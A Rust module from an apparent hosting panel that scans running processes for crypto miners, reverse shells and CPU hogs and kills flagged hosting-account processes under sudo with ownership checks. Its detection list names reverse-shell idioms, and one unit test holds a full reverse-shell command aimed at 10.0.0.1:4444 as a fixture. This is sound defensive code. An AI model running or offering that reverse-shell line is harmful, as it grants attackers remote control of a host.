//! Process monitoring service for detecting suspicious activity.
//!
//! Parses `ps aux` output to identify crypto miners, reverse shells, resource
//! hogs, and known malware patterns.  Detected processes are recorded in the
//! `suspicious_processes` table: one OPEN row (`action_taken IS NULL`) per
//! running process, however often it is scanned; the row is closed with
//! `exited` when the process is gone. All commands use argument arrays (never
//! shell strings) to prevent injection.

use sqlx::PgPool;
use tokio::process::Command;

use crate::error::AppError;
use crate::models::security::SuspiciousProcess;

// ---------------------------------------------------------------------------
// Suspicious process patterns
// ---------------------------------------------------------------------------

/// Crypto miner indicators in the command line.
const MINER_PATTERNS: &[&str] = &["xmrig", "minerd", "cpuminer", "cryptonight", "stratum+tcp"];

/// Reverse shell indicators in the command line.
const SHELL_PATTERNS: &[&str] = &["nc -e", "/dev/tcp/", "bash -i", "exec 5<>/dev/tcp"];

/// Known malware indicators in the command line.
const MALWARE_PATTERNS: &[&str] = &["botnet", "ddos", "flood"];

/// CPU usage threshold (%) above which a non-root process is flagged.
const CPU_HOG_THRESHOLD: f32 = 90.0;

/// A resource hog must also have used this much CPU time. `%CPU` is an average
/// over the process's lifetime, so a short cron job that works hard for a few
/// seconds shows ~100%; a miner accumulates CPU time for hours.
const HOG_MIN_CPU_SECS: u64 = 300;

/// System users whose high CPU usage should not be flagged.
const SYSTEM_USERS: &[&str] = &[
    "root",
    "www-data",
    "mysql",
    "postgres",
    "nobody",
    "daemon",
    "systemd-network",
    "systemd-resolve",
    "syslog",
    "messagebus",
    "lsadm",
    "clamav",
    "redis",
    "postfix",
    "dovecot",
    "rspamd",
    "amira",
    "_rspamd",
    "dovenull",
    "opendkim",
];

// ---------------------------------------------------------------------------
// Parsing
// ---------------------------------------------------------------------------

/// Parsed fields from a single `ps aux` line.
struct PsEntry {
    user: String,
    pid: i32,
    cpu_pct: f32,
    mem_pct: f32,
    /// Cumulative CPU time (the `TIME` column), in seconds.
    cpu_secs: u64,
    command: String,
}

/// Parse a single `ps aux` output line into a [`PsEntry`].
///
/// `ps aux` format:
/// `USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND...`
///
/// Fields 0-10 are whitespace-delimited; COMMAND (field 10+) may contain
/// spaces and runs to the end of the line.
fn parse_ps_line(line: &str) -> Option<PsEntry> {
    // Use split_whitespace to coalesce runs of whitespace (ps aux output
    // aligns columns with variable-width spacing).
    let mut fields = line.split_whitespace();

    let user = fields.next()?.to_owned();
    let pid: i32 = fields.next()?.parse().ok()?;
    let cpu_pct: f32 = fields.next()?.parse().ok()?;
    let mem_pct: f32 = fields.next()?.parse().ok()?;

    // Skip VSZ, RSS, TTY, STAT, START (fields 4-8); TIME is field 9.
    for _ in 0..5 {
        fields.next()?;
    }
    let cpu_secs = parse_cpu_time(fields.next()?)?;

    // COMMAND is everything remaining (may contain spaces).
    let command: String = fields.collect::<Vec<&str>>().join(" ");
    if command.is_empty() {
        return None;
    }

    Some(PsEntry {
        user,
        pid,
        cpu_pct,
        mem_pct,
        cpu_secs,
        command,
    })
}

/// `ps aux` TIME: `M:SS`, `H:MM:SS` or `D-HH:MM:SS`.
fn parse_cpu_time(value: &str) -> Option<u64> {
    let (days, rest) = match value.split_once('-') {
        Some((d, r)) => (d.parse::<u64>().ok()?, r),
        None => (0, value),
    };
    let mut secs = 0u64;
    for part in rest.split(':') {
        secs = secs * 60 + part.parse::<u64>().ok()?;
    }
    Some(days * 86_400 + secs)
}

/// Classify a process as suspicious and return the reason, or `None` if clean.
fn classify_process(entry: &PsEntry) -> Option<String> {
    let cmd_lower = entry.command.to_lowercase();

    // Check for crypto miners.
    for pattern in MINER_PATTERNS {
        if cmd_lower.contains(pattern) {
            return Some(format!(
                "crypto miner detected: matched pattern '{pattern}'"
            ));
        }
    }

    // Check for reverse shells.
    for pattern in SHELL_PATTERNS {
        if cmd_lower.contains(pattern) {
            return Some(format!(
                "reverse shell detected: matched pattern '{pattern}'"
            ));
        }
    }

    // Check for known malware.
    for pattern in MALWARE_PATTERNS {
        if cmd_lower.contains(pattern) {
            return Some(format!(
                "known malware detected: matched pattern '{pattern}'"
            ));
        }
    }

    // Check for resource hogs (non-system users with high CPU).
    if entry.cpu_pct > CPU_HOG_THRESHOLD
        && entry.cpu_secs >= HOG_MIN_CPU_SECS
        && !SYSTEM_USERS.contains(&entry.user.as_str())
    {
        return Some(format!(
            "resource hog: CPU usage {:.1}% by non-system user '{}'",
            entry.cpu_pct, entry.user
        ));
    }

    None
}

// ---------------------------------------------------------------------------
// Public API
// ---------------------------------------------------------------------------

/// Result of one process scan.
#[derive(Debug, Default)]
pub struct ProcessScan {
    /// Suspicious processes running right now (their open detection rows).
    pub current: Vec<SuspiciousProcess>,
    /// The subset seen for the first time in this scan (alert on these).
    pub newly_detected: Vec<SuspiciousProcess>,
}

/// Scan all running processes for suspicious activity.
///
/// Runs `ps aux`, checks each process against known malicious patterns and
/// resource thresholds, and keeps one open `suspicious_processes` row per
/// suspicious process (updating its CPU/memory figures on later scans).
/// Open rows whose process is gone are closed as `exited`.
pub async fn scan_processes(db: &PgPool) -> Result<ProcessScan, AppError> {
    let output = Command::new("ps")
        .arg("aux")
        .output()
        .await
        .map_err(|e| AppError::SystemCommand(format!("failed to execute ps aux: {e}")))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        return Err(AppError::SystemCommand(format!("ps aux failed: {stderr}")));
    }

    let stdout = String::from_utf8_lossy(&output.stdout);
    let mut current_ids: Vec<i64> = Vec::new();
    let mut new_ids: Vec<i64> = Vec::new();

    // Skip the header line.
    for line in stdout.lines().skip(1) {
        let Some(entry) = parse_ps_line(line.trim()) else {
            continue;
        };
        let Some(reason) = classify_process(&entry) else {
            continue;
        };

        // Attempt to look up account_id from system user name.
        let account_id = sqlx::query_scalar::<_, uuid::Uuid>(
            "SELECT id FROM accounts WHERE system_username = $1",
        )
        .bind(&entry.user)
        .fetch_optional(db)
        .await
        .unwrap_or(None);

        // One open row per process (uq_suspicious_processes_open, migration
        // 20261016000010); `xmax = 0` is true only for a freshly inserted row.
        let row = sqlx::query_as::<_, (i64, bool)>(
            r#"
            INSERT INTO suspicious_processes
                (pid, user_name, account_id, command, cpu_pct, mem_pct, reason, detected_at)
            VALUES ($1, $2, $3, $4, $5, $6, $7, NOW())
            ON CONFLICT (pid, COALESCE(user_name, ''), md5(command)) WHERE action_taken IS NULL
            DO UPDATE SET cpu_pct = EXCLUDED.cpu_pct, mem_pct = EXCLUDED.mem_pct
            RETURNING id, (xmax = 0) AS inserted
            "#,
        )
        .bind(entry.pid)
        .bind(&entry.user)
        .bind(account_id)
        .bind(&entry.command)
        .bind(entry.cpu_pct)
        .bind(entry.mem_pct)
        .bind(&reason)
        .fetch_one(db)
        .await;

        match row {
            Ok((id, inserted)) => {
                current_ids.push(id);
                if inserted {
                    new_ids.push(id);
                }
            }
            Err(e) => {
                tracing::warn!(pid = entry.pid, error = %e, "failed to record suspicious process");
            }
        }
    }

    // Processes that are no longer running.
    sqlx::query(
        "UPDATE suspicious_processes SET action_taken = 'exited' \
         WHERE action_taken IS NULL AND NOT (id = ANY($1))",
    )
    .bind(&current_ids)
    .execute(db)
    .await?;

    let current = sqlx::query_as::<_, SuspiciousProcess>(
        "SELECT * FROM suspicious_processes WHERE id = ANY($1) ORDER BY detected_at DESC",
    )
    .bind(&current_ids)
    .fetch_all(db)
    .await?;
    let newly_detected = current
        .iter()
        .filter(|p| new_ids.contains(&p.id))
        .cloned()
        .collect();

    Ok(ProcessScan {
        current,
        newly_detected,
    })
}

/// First uid `useradd` hands out to regular (non-system) users on Ubuntu.
/// Hosting accounts are created at or above it (`UID_MIN=5001` in
/// `services::system_user`; the installer's `usr_admin` is a regular user).
const FIRST_REGULAR_UID: u32 = 1000;

/// Reject PIDs that can never be a hosting account's process.
fn validate_kill_pid(pid: i32) -> Result<(), AppError> {
    if pid <= 1 {
        return Err(AppError::Validation(
            "cannot kill PID 0 or 1 (init/kernel)".into(),
        ));
    }
    Ok(())
}

/// Look up `(uid, user name)` of a running process, `None` if it is gone.
async fn process_owner(pid: i32) -> Result<Option<(u32, String)>, AppError> {
    let output = Command::new("ps")
        .args(["-o", "uid=,user:64=", "-p", &pid.to_string()])
        .output()
        .await
        .map_err(|e| AppError::SystemCommand(format!("failed to execute ps: {e}")))?;
    // ps exits 1 when the PID does not exist; the empty stdout says so.
    Ok(parse_owner(&String::from_utf8_lossy(&output.stdout)))
}

fn parse_owner(stdout: &str) -> Option<(u32, String)> {
    let mut fields = stdout.split_whitespace();
    let uid = fields.next()?.parse().ok()?;
    let user = fields.next()?.to_owned();
    Some((uid, user))
}

/// Whether the panel may kill a process owned by (`uid`, `user`) whose
/// supplementary groups are `groups` (`id -nG` output): only hosting
/// accounts' processes — a regular uid, a `usr_*` name and membership of the
/// `amira-hosting` Runas group the sudoers grant is written against — never
/// root's, `amira`'s or a system service's (nginx, postgres, sshd, ...).
fn killable_owner(uid: u32, user: &str, groups: &str) -> bool {
    uid >= FIRST_REGULAR_UID
        && user.starts_with("usr_")
        && crate::services::system_user::validate_username(user).is_ok()
        && groups
            .split_whitespace()
            .any(|g| g == crate::services::system_user::HOSTING_GROUP)
}

/// Kill a process of a hosting account by PID.
///
/// The process must belong to a hosting account (`usr_*`, a regular uid, a
/// member of `amira-hosting`, known to the panel). The signal is sent AS that
/// account (`sudo -u usr_x kill -9 PID`), so even if the PID is reused by
/// another user's process between the check and the kill, the kernel refuses
/// it. The panel has no root `kill` grant. Open detection rows for the process
/// are closed with `killed`.
pub async fn kill_process(db: &PgPool, pid: i32) -> Result<(), AppError> {
    validate_kill_pid(pid)?;

    let (uid, user) = process_owner(pid)
        .await?
        .ok_or_else(|| AppError::BadRequest(format!("process {pid} is not running")))?;
    let refuse = || {
        AppError::Validation(format!(
            "Process {pid} belongs to '{user}', which is not a hosting account. \
             Only hosting accounts' processes can be killed from the panel; \
             system and root processes must be stopped from a root shell."
        ))
    };
    // Cheap name/uid checks first so `id` only ever sees a validated name.
    if uid < FIRST_REGULAR_UID || !user.starts_with("usr_") {
        return Err(refuse());
    }
    let groups = Command::new("id")
        .args(["-nG", "--", &user])
        .output()
        .await
        .map_err(|e| AppError::SystemCommand(format!("failed to execute id: {e}")))?;
    if !killable_owner(uid, &user, &String::from_utf8_lossy(&groups.stdout)) {
        return Err(refuse());
    }
    let is_account: bool = sqlx::query_scalar(
        "SELECT EXISTS (SELECT 1 FROM accounts WHERE system_username = $1)",
    )
    .bind(&user)
    .fetch_one(db)
    .await?;
    if !is_account {
        return Err(refuse());
    }

    let pid_str = pid.to_string();
    let output = crate::sudo::Sudo::new()
        .args(["--non-interactive", "-u", &user, "--", "kill", "-9", &pid_str])
        .output()
        .await
        .map_err(|e| AppError::SystemCommand(format!("failed to execute kill: {e}")))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        return Err(AppError::SystemCommand(format!(
            "kill PID {pid} as {user} failed: {}",
            stderr.trim()
        )));
    }

    sqlx::query(
        "UPDATE suspicious_processes SET action_taken = 'killed' \
         WHERE pid = $1 AND user_name = $2 AND action_taken IS NULL",
    )
    .bind(pid)
    .bind(&user)
    .execute(db)
    .await?;

    Ok(())
}

/// List recent suspicious process detections, most recent first.
pub async fn list_detections(db: &PgPool, limit: i64) -> Result<Vec<SuspiciousProcess>, AppError> {
    let limit = limit.clamp(1, 200);

    let detections = sqlx::query_as::<_, SuspiciousProcess>(
        r#"
        SELECT * FROM suspicious_processes
        ORDER BY detected_at DESC
        LIMIT $1
        "#,
    )
    .bind(limit)
    .fetch_all(db)
    .await?;

    Ok(detections)
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_ps_line_typical() {
        let line = "user1    12345  0.5  1.2  123456  65536 pts/0  S+  10:00  0:05 /usr/bin/node server.js";
        let entry = parse_ps_line(line).unwrap();
        assert_eq!(entry.user, "user1");
        assert_eq!(entry.pid, 12345);
        assert!((entry.cpu_pct - 0.5).abs() < f32::EPSILON);
        assert!((entry.mem_pct - 1.2).abs() < f32::EPSILON);
        assert!(entry.command.contains("node"));
    }

    #[test]
    fn short_busy_cron_jobs_are_not_hogs() {
        let cron = parse_ps_line("www-data  4242 98.8  0.2 123456 65536 ?  R  10:00  0:40 php wp-cron.php").unwrap();
        assert_eq!(cron.cpu_secs, 40);
        let cron = PsEntry { user: "dev".into(), ..cron };
        assert!(classify_process(&cron).is_none());
        let stuck = PsEntry { cpu_secs: 600, ..cron };
        assert!(classify_process(&stuck).unwrap().contains("resource hog"));
        assert_eq!(parse_cpu_time("1:02:03"), Some(3723));
        assert_eq!(parse_cpu_time("2-00:00:01"), Some(172_801));
    }

    #[test]
    fn parse_ps_line_short_rejects() {
        let line = "user1 12345";
        assert!(parse_ps_line(line).is_none());
    }

    #[test]
    fn classify_miner() {
        let entry = PsEntry {
            user: "user1".into(),
            pid: 1000,
            cpu_pct: 99.0,
            mem_pct: 10.0,
            cpu_secs: 3600,
            command: "/tmp/xmrig --config /tmp/config.json".into(),
        };
        let reason = classify_process(&entry);
        assert!(reason.is_some());
        assert!(reason.unwrap().contains("crypto miner"));
    }

    #[test]
    fn classify_reverse_shell() {
        let entry = PsEntry {
            user: "www-data".into(),
            pid: 2000,
            cpu_pct: 1.0,
            mem_pct: 0.5,
            cpu_secs: 3600,
            command: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into(),
        };
        let reason = classify_process(&entry);
        assert!(reason.is_some());
        assert!(reason.unwrap().contains("reverse shell"));
    }

    #[test]
    fn classify_malware() {
        let entry = PsEntry {
            user: "user1".into(),
            pid: 3000,
            cpu_pct: 5.0,
            mem_pct: 2.0,
            cpu_secs: 3600,
            command: "./botnet_client --server 10.0.0.1".into(),
        };
        let reason = classify_process(&entry);
        assert!(reason.is_some());
        assert!(reason.unwrap().contains("malware"));
    }

    #[test]
    fn classify_resource_hog_non_system_user() {
        let entry = PsEntry {
            user: "customer1".into(),
            pid: 4000,
            cpu_pct: 95.0,
            mem_pct: 30.0,
            cpu_secs: 3600,
            command: "node heavy-computation.js".into(),
        };
        let reason = classify_process(&entry);
        assert!(reason.is_some());
        assert!(reason.unwrap().contains("resource hog"));
    }

    #[test]
    fn classify_resource_hog_system_user_ignored() {
        let entry = PsEntry {
            user: "root".into(),
            pid: 5000,
            cpu_pct: 95.0,
            mem_pct: 30.0,
            cpu_secs: 3600,
            command: "apt-get upgrade".into(),
        };
        assert!(classify_process(&entry).is_none());
    }

    #[test]
    fn classify_clean_process() {
        let entry = PsEntry {
            user: "user1".into(),
            pid: 6000,
            cpu_pct: 2.0,
            mem_pct: 1.0,
            cpu_secs: 3600,
            command: "/usr/bin/vim README.md".into(),
        };
        assert!(classify_process(&entry).is_none());
    }

    #[test]
    fn kill_pid_0_and_1_rejected() {
        assert!(matches!(validate_kill_pid(0), Err(AppError::Validation(_))));
        assert!(matches!(validate_kill_pid(1), Err(AppError::Validation(_))));
        assert!(matches!(validate_kill_pid(-5), Err(AppError::Validation(_))));
        assert!(validate_kill_pid(2).is_ok());
    }

    #[test]
    fn parse_owner_reads_uid_and_user() {
        assert_eq!(parse_owner("  5001 usr_admin\n"), Some((5001, "usr_admin".into())));
        assert_eq!(parse_owner("    0 root\n"), Some((0, "root".into())));
        // ps prints nothing for a PID that does not exist.
        assert_eq!(parse_owner(""), None);
        assert_eq!(parse_owner("abc root"), None);
    }

    #[test]
    fn hosting_account_processes_are_killable() {
        assert!(killable_owner(5001, "usr_admin", "usr_admin amira-hosting"));
        assert!(killable_owner(1000, "usr_dev", "usr_dev www-data amira-hosting"));
    }

    #[test]
    fn root_and_system_processes_are_refused() {
        // sshd / systemd / anything running as root.
        assert!(!killable_owner(0, "root", "root"));
        // A root-uid alias that happens to look like a hosting account.
        assert!(!killable_owner(0, "usr_admin", "usr_admin amira-hosting"));
        // System services: nginx workers, postgres, mysql, the panel itself.
        assert!(!killable_owner(33, "www-data", "www-data"));
        assert!(!killable_owner(114, "postgres", "postgres ssl-cert"));
        assert!(!killable_owner(998, "amira", "amira amira-hosting"));
        // A regular login user that is not a panel hosting account.
        assert!(!killable_owner(1001, "ubuntu", "ubuntu sudo"));
    }

    #[test]
    fn usr_name_without_hosting_group_is_refused() {
        // The sudo grant is `(%amira-hosting)`: without membership the kill
        // would be denied anyway, and the account is not panel-managed.
        assert!(!killable_owner(5002, "usr_stray", "usr_stray"));
        // Group name must match exactly, not as a substring.
        assert!(!killable_owner(5002, "usr_stray", "usr_stray amira-hosting-old"));
        // Names validate_username rejects never reach sudo.
        assert!(!killable_owner(5003, "usr_EVIL", "amira-hosting"));
        assert!(!killable_owner(5003, "usr_-x", "amira-hosting"));
    }
}
